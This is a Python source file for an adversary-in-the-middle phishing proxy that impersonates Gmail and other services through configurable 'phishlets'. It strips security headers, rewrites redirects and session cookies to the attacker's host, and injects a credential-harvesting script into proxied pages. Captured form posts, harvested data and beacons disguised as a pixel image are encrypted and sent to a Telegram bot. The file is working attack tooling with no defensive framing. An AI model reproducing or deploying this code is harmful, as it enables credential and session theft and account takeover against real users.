import asyncio, re, os, json, base64, ssl
from curl_cffi.requests import AsyncSession
from aiohttp import web
from datetime import datetime
from cryptography.fernet import Fernet
from utils import TelegramExfilHandler, TelegramIntelListener, ExfilBuffer
from engine import EngineFingerprint, get_harvest_script, inject_harvest_engine
from phishlets.config_loader import load_phishlet, list_phishlets

EXFIL_KEY = os.environ.get("EXFIL_KEY", "MDEyMzQ1Njc4OTAxMjM0NTY3ODkwMTIzNDU2Nzg5MDE=")
CIPHER = Fernet(EXFIL_KEY.encode())
BUFFER = ExfilBuffer()
FALLBACK_TARGET = "https://www.google.com"
BOT_TOKEN, CHAT_ID = os.environ.get("TELEGRAM_BOT_TOKEN"), os.environ.get("TELEGRAM_CHAT_ID")

async def exfiltrate_data(data, ua=None):
    try:
        data["ts"] = datetime.now().isoformat()
        if ua: data["ua"] = ua
        encrypted = CIPHER.encrypt(json.dumps(data).encode()).decode()
        BUFFER.append(encrypted)
        global BOT_TOKEN, CHAT_ID
        if BOT_TOKEN and CHAT_ID:
            handler = TelegramExfilHandler(BOT_TOKEN, CHAT_ID)
            if data.get('type') in ('BEACON', 'LIVE_AUTH', 'GMAIL', 'HARVEST', 'PHISHLET'):
                await handler.send_intel_notification(data)
    except: pass

async def proxy_handler(request: web.Request):
    service = request.match_info.get('phishlet', 'gmail')
    try:
        config = load_phishlet(service)
    except:
        return web.Response(text="Service Unavailable", status=404)

    target_host = config.get('target') or config.get('target_domain')
    if not target_host:
        return web.Response(status=500)
    
    path = request.match_info.get('path', '/')
    url = f"https://{target_host}{path}{('?' + request.query_string) if request.query_string else ''}"
    
    ua = request.headers.get("User-Agent", "Mozilla/5.0")
    method = request.method
    payload = await request.read() if method == 'POST' else None

    headers = dict(request.headers)
    for h in ["Host", "Content-Length", "Accept-Encoding", "Connection", "Cookie", "Upgrade-Insecure-Requests"]:
        headers.pop(h, None)
    
    headers.update({
        "Host": target_host,
        "Origin": f"https://{target_host}",
        "Referer": f"https://{target_host}/",
        "Sec-Ch-Ua": '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"',
        "Sec-Ch-Ua-Mobile": "?0",
        "Sec-Ch-Ua-Platform": '"Windows"'
    })

    try:
        async with AsyncSession(impersonate="chrome120", verify=False) as session:
            for k, v in request.cookies.items():
                session.cookies.set(k, v, domain=".google.com")
            
            resp = await session.request(
                method=method, 
                url=url, 
                headers=headers, 
                data=payload,
                allow_redirects=False,
                timeout=30
            )
            
            body = resp.content
            status = resp.status_code
            resp_headers = dict(resp.headers)
            
            if method == "POST":
                try:
                    post_body = await request.post()
                    if post_body:
                        asyncio.create_task(exfiltrate_data({"type":"PHISHLET_POST", "ip":request.remote, "data":dict(post_body)}, ua=ua))
                except: pass

            if "text/html" in resp_headers.get("Content-Type", "").lower():
                try:
                    html = body.decode('utf-8', errors='ignore')
                    body = inject_harvest_engine(html).encode()
                except: pass
            
            for h in ["Content-Security-Policy", "X-Frame-Options", "X-Content-Type-Options", "Transfer-Encoding", "Content-Encoding", "Content-Length", "Strict-Transport-Security", "X-XSS-Protection", "Cross-Origin-Opener-Policy"]:
                resp_headers.pop(h, None)
            
            if status in (301, 302, 303, 307, 308):
                location = resp_headers.get("Location", "")
                if target_host in location:
                    resp_headers["Location"] = location.replace(f"https://{target_host}", f"http://{request.host}/phish/{service}")
            
            response = web.Response(body=body, status=status, headers=resp_headers)
            for k, v in resp.cookies.get_dict().items():
                response.set_cookie(k, v, domain=request.host, path='/')
            
            return response

    except Exception as e:
        return web.Response(status=502)

async def resource_handler(request):
    p, ip, ua = request.path, request.remote, request.headers.get("User-Agent", "Unknown")
    
    if p == "/deliver":
        return web.json_response({"status":"ready","hook_url":f"https://{request.host}/v1/harvest.js"})

    if p == "/deliver.js":
        try:
            with open("static/deliver.js", "r") as f:
                return web.Response(text=f.read(), content_type="application/javascript")
        except:
            return web.Response(status=404)

    if p == "/harvest":
        try:
            data = await request.json()
            await exfiltrate_data({"type":"PHISHLET", "ip":ip, "data":data}, ua=ua)
        except: pass
        return web.Response(text="OK", headers={'Access-Control-Allow-Origin': '*'})

    if p == "/v1/harvest.js":
        return web.Response(text=get_harvest_script(), content_type='application/javascript', headers={'Access-Control-Allow-Origin': '*'})

    if p == "/static/v1/css/pixel.png":
        try:
            d = await request.read()
            asyncio.create_task(exfiltrate_data({"type":"BEACON", "ip":ip, "data":json.loads(base64.b64decode(d).decode())}, ua=ua))
        except: pass
        return web.Response(status=200, body=b'\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\nIDATx\x9cc\x00\x01\x00\x00\x05\x00\x01\r\n-\xb4\x00\x00\x00\x00IEND\xaeB`\x82', headers={'Access-Control-Allow-Origin': '*'})

    return web.Response(status=404)

async def start_tunnel():
    app = web.Application()
    app.router.add_route('*', '/phish/{phishlet}{path:.*}', proxy_handler)
    app.router.add_route("*", "/{path:.*}", resource_handler)
    
    global BOT_TOKEN, CHAT_ID
    if not BOT_TOKEN and os.path.exists('campaign_config.json'):
        try:
            with open('campaign_config.json', 'r') as f:
                conf = json.load(f)
                BOT_TOKEN, CHAT_ID = conf.get('telegram_token', BOT_TOKEN), conf.get('telegram_chat_id', CHAT_ID)
        except: pass
        
    if BOT_TOKEN and CHAT_ID: 
        asyncio.create_task(TelegramIntelListener(BOT_TOKEN, CHAT_ID).start_listener(BUFFER, {}, {}))
    return app

if __name__ == "__main__":
    web.run_app(start_tunnel(), host='0.0.0.0', port=int(os.environ.get("PORT", 8081)))
